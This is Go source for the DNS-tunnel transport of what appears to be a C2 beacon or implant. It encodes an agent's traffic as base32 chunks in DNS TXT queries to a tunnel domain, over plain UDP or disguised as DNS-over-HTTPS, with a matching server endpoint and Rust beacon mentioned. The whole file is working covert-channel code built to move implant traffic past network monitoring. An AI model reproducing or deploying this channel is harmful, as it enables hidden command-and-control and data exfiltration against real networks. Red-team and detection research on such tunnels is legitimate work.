package beacon

import (
	"bytes"
	"crypto/tls"
	"encoding/base32"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strings"
	"sync"
	"time"
)

// The DNS tunnel transports of the Go beacon: `dns` (queries over UDP to a
// resolver) and `doh` (the same queries as RFC 8484 `application/dns-message`
// posts over HTTPS).
//
// The wire format is the tunnel's, shared with the Rust beacon and the
// server's dnstun endpoint:
//
//	query   <seq>.<chunk>.<agent>.<domain>   (chunk is base32, "-" when empty)
//	answer  TXT records, each one base32 of a slice of the next frame
//
// Both directions are a byte stream chopped into queries: every Write
// appends to the out-buffer, every Read polls with the next chunk until
// an answer carries bytes back.  The bytes themselves are the ones a TCP
// connection would carry -- length-prefixed frames -- so the handshake
// and the session above this layer cannot tell which carrier brought
// them.  The only difference the tunnel makes is latency: a Read here is
// a conversation, chunk by chunk.
//
// The Rust beacon speaks `dns` but not `doh`: it has no TLS stack by
// design, and DNS over HTTPS without TLS is just DNS with extra steps.
// This beacon has TLS in its standard library, so it carries both.

// dohChunkSize is the payload of one query, the tunnel's 32 bytes.
const dohChunkSize = 32

// ednsUDPSize is the UDP payload size the query advertises with EDNS:
// large enough that an answer carries a dozen chunks, small enough that
// every resolver since the 2019 flag day honours it.  A resolver that
// truncates anyway answers with TC set, and the carrier refuses the
// answer instead of committing the chunk against half of it.
const ednsUDPSize = 1232

// maxPollFailures is how many exchanges in a row may fail before a Read
// gives up: a lost answer is ordinary on UDP, a dead resolver is a
// failed cycle.
const maxPollFailures = 4

// maxPollWait bounds the pause between polls that carried nothing: an
// idle wait slows down instead of asking at the base rate forever.
const maxPollWait = time.Second

// dohB32 is the tunnel's chunk alphabet: RFC 4648 base32, no padding.
var dohB32 = base32.StdEncoding.WithPadding(base32.NoPadding)

// dnsCarrier carries one DNS wire-format query and returns the answer's
// wire format.  UDP and HTTPS differ only in the carrying.
type dnsCarrier interface {
	exchange(query []byte) ([]byte, error)
}

// udpCarrier asks a resolver over UDP, the classic tunnel shape.
type udpCarrier struct {
	// addr is the resolver address, "host:port".
	addr string
	// timeout bounds one exchange.
	timeout time.Duration
}

func (u udpCarrier) exchange(query []byte) ([]byte, error) {
	conn, err := net.DialTimeout("udp", u.addr, u.timeout)
	if err != nil {
		return nil, fmt.Errorf("dns: dial %s: %w", u.addr, err)
	}
	defer conn.Close()
	if u.timeout > 0 {
		_ = conn.SetDeadline(time.Now().Add(u.timeout))
	}
	if _, err := conn.Write(query); err != nil {
		return nil, fmt.Errorf("dns: send: %w", err)
	}
	buf := make([]byte, 4096)
	n, err := conn.Read(buf)
	if err != nil {
		return nil, fmt.Errorf("dns: no answer: %w", err)
	}
	// A truncated answer carries only part of what the server built, and
	// committing the chunk against it would lose the rest silently.
	if n >= 3 && buf[2]&0x02 != 0 {
		return nil, fmt.Errorf("dns: answer truncated (TC) by %s", u.addr)
	}
	return buf[:n], nil
}

// httpsCarrier posts the query to a DoH resolver (RFC 8484 section 4).
type httpsCarrier struct {
	// url is the resolver endpoint the queries are posted to.
	url string
	// client carries the posts, with the deadline already on it.
	client *http.Client
}

func newHTTPSCarrier(url string, timeout time.Duration, tlsConf *tls.Config) *httpsCarrier {
	transport := http.DefaultTransport.(*http.Transport).Clone()
	if tlsConf != nil {
		transport.TLSClientConfig = tlsConf
	}
	client := &http.Client{Timeout: timeout, Transport: transport}
	return &httpsCarrier{url: url, client: client}
}

func (h *httpsCarrier) exchange(query []byte) ([]byte, error) {
	req, err := http.NewRequest(http.MethodPost, h.url, bytes.NewReader(query))
	if err != nil {
		return nil, fmt.Errorf("doh: %w", err)
	}
	req.Header.Set("Content-Type", "application/dns-message")
	req.Header.Set("Accept", "application/dns-message")
	resp, err := h.client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("doh: %w", err)
	}
	defer resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("doh: resolver answered %d", resp.StatusCode)
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 65536))
	if err != nil {
		return nil, fmt.Errorf("doh: read answer: %w", err)
	}
	return body, nil
}

// dohAddr is the address a tunnel connection reports: the carrier's shape,
// not a socket's.
type dohAddr struct{ label string }

func (a dohAddr) Network() string { return "doh" }

func (a dohAddr) String() string { return a.label }

// dohConn is a net.Conn over the tunnel: Writes queue stream bytes,
// Reads poll them out chunk by chunk.
type dohConn struct {
	// carrier is how one query travels: UDP or HTTPS.
	carrier dnsCarrier
	// domain is the tunnel domain the queries belong to.
	domain string
	// agent is the base32 label of the agent id.
	agent string
	// label is what LocalAddr/RemoteAddr report.
	label string
	// timeout bounds one exchange.
	timeout time.Duration
	// pollDelay is the pause between two polls that carried nothing.
	pollDelay time.Duration

	// mu guards the buffers and the sequence below.
	mu sync.Mutex
	// readMu serialises Reads: one logical reader polls at a time, so
	// two Reads cannot interleave their chunks and sequence numbers.
	readMu sync.Mutex
	// out is the stream bytes still waiting to be queried out.
	out []byte
	// in is the stream bytes received and not yet read.
	in []byte
	// seq is the sequence number of the next query.
	seq uint64
	// closed is set by Close.
	closed bool
	// readDeadline bounds a Read, the way a socket deadline would.
	readDeadline time.Time
	// writeDeadline is recorded for the net.Conn contract; Writes do
	// not block, so nothing waits on it.
	writeDeadline time.Time
}

// newDoHConn builds a tunnel connection for one cycle.  A fresh
// connection restarts the sequence at zero, like the Rust beacon's
// channel does; the server recognises a repeated query and answers it
// with the same bytes, so a restarted cycle cannot lose a frame to its
// own restart.
func newDoHConn(carrier dnsCarrier, domain, agentID string, timeout time.Duration) *dohConn {
	if timeout <= 0 {
		timeout = 10 * time.Second
	}
	conn := &dohConn{carrier: carrier, label: domain, timeout: timeout}
	conn.domain = strings.TrimSuffix(strings.ToLower(domain), ".")
	conn.agent = strings.ToLower(dohB32.EncodeToString([]byte(agentID)))
	conn.pollDelay = 200 * time.Millisecond
	return conn
}

func (c *dohConn) Write(p []byte) (int, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	if c.closed {
		return 0, net.ErrClosed
	}
	c.out = append(c.out, p...)
	return len(p), nil
}

func (c *dohConn) Read(p []byte) (int, error) {
	// One logical reader at a time: two Reads polling at once would
	// interleave their chunks and sequence numbers in the out-buffer.
	c.readMu.Lock()
	defer c.readMu.Unlock()

	base := c.pollDelay
	if base <= 0 {
		base = 200 * time.Millisecond
	}
	wait := base
	failures := 0
	for {
		c.mu.Lock()
		if len(c.in) > 0 {
			n := copy(p, c.in)
			c.in = c.in[n:]
			if len(c.in) == 0 {
				// Release the backing array: a re-sliced buffer
				// otherwise keeps the largest burst alive for the
				// life of the connection.
				c.in = nil
			}
			c.mu.Unlock()
			return n, nil
		}
		closed := c.closed
		deadline := c.readDeadline
		c.mu.Unlock()

		if closed {
			return 0, net.ErrClosed
		}
		if !deadline.IsZero() && time.Now().After(deadline) {
			return 0, os.ErrDeadlineExceeded
		}
		if err := c.poll(); err != nil {
			// A lost answer is ordinary on UDP: the chunk and its
			// sequence number were not committed, so the next poll
			// repeats the query, and the server answers a repeat
			// with the answer it built for it the first time.  A
			// resolver that stays dead fails the read instead.
			failures++
			if failures >= maxPollFailures {
				if !deadline.IsZero() && time.Now().After(deadline) {
					return 0, os.ErrDeadlineExceeded
				}
				return 0, err
			}
			pollPause(base, deadline)
			continue
		}
		failures = 0
		// An answer that carried bytes is delivered on the next pass
		// without a pause: the poll pause is for answers that carried
		// nothing, and it grows while the tunnel stays quiet so an
		// idle wait does not ask five times a second forever.
		c.mu.Lock()
		have := len(c.in) > 0
		c.mu.Unlock()
		if have {
			wait = base
			continue
		}
		pollPause(wait, deadline)
		wait *= 2
		if wait > maxPollWait {
			wait = maxPollWait
		}
	}
}

// pollPause sleeps for d, but not past the deadline: a Read that is out
// of time reports the deadline on the next pass instead of sleeping
// through it.
func pollPause(d time.Duration, deadline time.Time) {
	if d <= 0 {
		return
	}
	if !deadline.IsZero() {
		if rem := time.Until(deadline); rem < d {
			d = rem
		}
	}
	if d > 0 {
		time.Sleep(d)
	}
}

// poll sends the next chunk of the out-buffer and folds whatever the
// answer carried into the in-buffer.
//
// The chunk leaves the buffer and the sequence number advances only
// when the exchange succeeds.  A query whose answer was lost is sent
// again under the same number, and the server recognises the repeat
// and answers with the bytes it built for it the first time: taking
// the chunk here would punch a hole in the middle of a frame.
func (c *dohConn) poll() error {
	c.mu.Lock()
	take := minInt(len(c.out), dohChunkSize)
	chunk := append([]byte(nil), c.out[:take]...)
	seq := c.seq
	c.mu.Unlock()

	name := dohQueryName(seq, chunk, c.agent, c.domain)
	query := buildDNSQuery(uint16(seq), name)
	resp, err := c.carrier.exchange(query)
	if err != nil {
		return err
	}
	texts := parseTXTTxts(resp)

	c.mu.Lock()
	defer c.mu.Unlock()
	if c.closed {
		return nil
	}
	if take > len(c.out) {
		take = len(c.out)
	}
	c.out = c.out[take:]
	if len(c.out) == 0 {
		c.out = nil
	}
	c.seq++
	for _, text := range texts {
		if decoded, err := dohB32.DecodeString(strings.ToUpper(text)); err == nil {
			c.in = append(c.in, decoded...)
		}
	}
	return nil
}

func (c *dohConn) Close() error {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.closed = true
	c.out = nil
	c.in = nil
	return nil
}

func (c *dohConn) LocalAddr() net.Addr { return dohAddr{label: c.label} }

func (c *dohConn) RemoteAddr() net.Addr { return dohAddr{label: c.label} }

func (c *dohConn) SetDeadline(t time.Time) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.readDeadline = t
	c.writeDeadline = t
	return nil
}

func (c *dohConn) SetReadDeadline(t time.Time) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.readDeadline = t
	return nil
}

func (c *dohConn) SetWriteDeadline(t time.Time) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.writeDeadline = t
	return nil
}

// dohQueryName is the tunnel name of one query:
// `<seq>.<chunk>.<agent>.<domain>`, with `-` for an empty chunk.
func dohQueryName(seq uint64, chunk []byte, agentLabel, domain string) string {
	payload := "-"
	if len(chunk) > 0 {
		payload = strings.ToLower(dohB32.EncodeToString(chunk))
	}
	return fmt.Sprintf("%08x.%s.%s.%s", seq, payload, agentLabel, domain)
}

// buildDNSQuery packs one TXT question in DNS wire format, the packet a
// resolver forwards towards the tunnel domain.
func buildDNSQuery(id uint16, name string) []byte {
	out := make([]byte, 0, 64)
	var word [2]byte
	put := func(v uint16) {
		binary.BigEndian.PutUint16(word[:], v)
		out = append(out, word[:]...)
	}
	put(id)
	// RD=1, one question and one additional: the EDNS OPT below.
	put(0x0100)
	put(1)
	put(0)
	put(0)
	put(1)
	for _, label := range strings.Split(name, ".") {
		if label == "" {
			continue
		}
		bytesLabel := label
		if len(bytesLabel) > 63 {
			bytesLabel = bytesLabel[:63]
		}
		out = append(out, byte(len(bytesLabel)))
		out = append(out, bytesLabel...)
	}
	out = append(out, 0)
	// qtype TXT, qclass IN.
	put(16)
	put(1)
	// The EDNS OPT record: the root name, type 41, the payload size the
	// resolver may answer with, no options.  Without it the answer is
	// capped at 512 bytes and a frame drains a few chunks per query.
	out = append(out, 0)
	put(41)
	put(ednsUDPSize)
	put(0)
	put(0)
	put(0)
	return out
}

// skipDNSName returns the offset just past a (possibly compressed) name.
func skipDNSName(data []byte, offset int) int {
	for offset < len(data) {
		length := int(data[offset])
		if length == 0 {
			return offset + 1
		}
		if length&0xc0 == 0xc0 {
			return offset + 2
		}
		offset += 1 + length
	}
	return offset
}

// parseTXTTxts reads the TXT character-strings of an answer, one per
// record, the way the Rust beacon's parser does.
func parseTXTTxts(data []byte) []string {
	var out []string
	if len(data) < 12 {
		return out
	}
	questions := int(binary.BigEndian.Uint16(data[4:6]))
	answers := int(binary.BigEndian.Uint16(data[6:8]))
	offset := 12
	for i := 0; i < questions; i++ {
		offset = skipDNSName(data, offset) + 4
		if offset > len(data) {
			return out
		}
	}
	for i := 0; i < answers; i++ {
		offset = skipDNSName(data, offset)
		if offset+10 > len(data) {
			break
		}
		rtype := binary.BigEndian.Uint16(data[offset : offset+2])
		rdlength := int(binary.BigEndian.Uint16(data[offset+8 : offset+10]))
		offset += 10
		if offset+rdlength > len(data) {
			break
		}
		// rtype TXT carries one character-string per record.
		if rtype == 16 {
			rdata := data[offset : offset+rdlength]
			if len(rdata) > 0 {
				length := int(rdata[0])
				if length+1 <= len(rdata) {
					out = append(out, string(rdata[1:1+length]))
				}
			}
		}
		offset += rdlength
	}
	return out
}
